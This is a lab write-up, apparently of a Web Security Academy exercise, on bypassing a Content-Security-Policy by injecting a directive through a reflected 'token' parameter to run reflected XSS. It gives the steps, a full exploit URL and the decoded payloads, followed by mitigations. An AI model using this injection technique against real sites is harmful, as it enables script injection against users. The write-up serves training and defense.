# Reflected XSS Protected by CSP, with CSP Bypass

## Vulnerability Name

Reflected cross-site scripting with CSP directive injection.

## Description

The application reflected the `search` parameter into the page and also reflected a controllable `token` value inside the `Content-Security-Policy` header. By injecting a new CSP directive, inline script execution became allowed for script elements.

## Exploitation Steps

1. Opened the reflected search page in Chrome through Burp and confirmed a normal script payload was blocked by CSP.
2. Checked the response in Burp Proxy and identified that the `token` value was reflected into the CSP header.
3. Added a `script-src-elem` directive through the `token` parameter.
4. Loaded the reflected script payload with the CSP override.
5. Confirmed the alert executed and the lab banner changed to `Solved`.

## Payloads Used

```text
https://0a6c00070380589e809b035b004d0078.web-security-academy.net/?search=%3Cscript%3Ealert%281%29%3C%2Fscript%3E&token=;script-src-elem%20%27unsafe-inline%27
```

Decoded payload components:

```html
<script>alert(1)</script>
```

```text
;script-src-elem 'unsafe-inline'
```

## Mitigation Techniques

- Do not build CSP headers from user-controlled input.
- Validate and encode reflected parameters before rendering.
- Use a fixed CSP policy generated server-side.
- Avoid `unsafe-inline`; use nonces or hashes when inline scripts are unavoidable.

## Key Learnings

CSP can reduce exploitability, but it becomes part of the attack surface if any directive value is influenced by user input. Header injection can turn a blocking policy into an enabling policy.
